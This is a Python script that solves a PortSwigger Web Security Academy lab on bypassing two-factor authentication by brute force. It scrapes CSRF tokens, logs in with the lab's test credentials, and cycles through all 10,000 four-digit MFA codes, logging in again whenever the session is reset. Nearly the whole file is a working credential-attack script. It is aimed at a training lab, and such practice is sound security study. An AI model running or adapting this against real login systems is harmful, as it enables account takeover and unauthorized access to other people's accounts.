"""2FA bypass using a brute-force attack.

Lab: https://portswigger.net/web-security/authentication/multi-factor/lab-2fa-bypass-using-a-brute-force-attack
"""

import random
import re

import requests

BASE = "https://LAB-ID.web-security-academy.net"  # fill with your live lab URL
codes = [f"{i:04d}" for i in range(10000)]


def get_csrf(html):
    result = re.search(r'name="csrf" value="([^"]+)"', html)

    assert result, "CSRF token not found on page"

    return result.group(1)


def login():
    session = requests.Session()
    request = session.get(f"{BASE}/login")
    csrf = get_csrf(request.text)

    session.post(
        f"{BASE}/login",
        data={"csrf": csrf, "username": "carlos", "password": "montoya"},
    )

    request_login2 = session.get(f"{BASE}/login2")

    return session, get_csrf(request_login2.text)


found = None
passes = 1

while not found:
    print(f"[pass {passes}] denemeye başladım...")

    random.shuffle(codes)
    session, csrf2 = login()

    for i, code in enumerate(codes):
        response = session.post(
            f"{BASE}/login2",
            data={
                "csrf": csrf2,
                "mfa-code": code,
            },
            allow_redirects=False,
        )

        location = response.headers.get("Location", "")

        if response.status_code == 302 and "my-account" in location:
            found = code
            print(f"Found code: {code}")
            print(f"Account: {session.get(f'{BASE}/my-account').status_code}")
            break
        if response.status_code not in (200, 302):
            session, csrf2 = login()
        if i % 1000 == 0:
            print(f"  ...{i} denendi")

    passes += 1
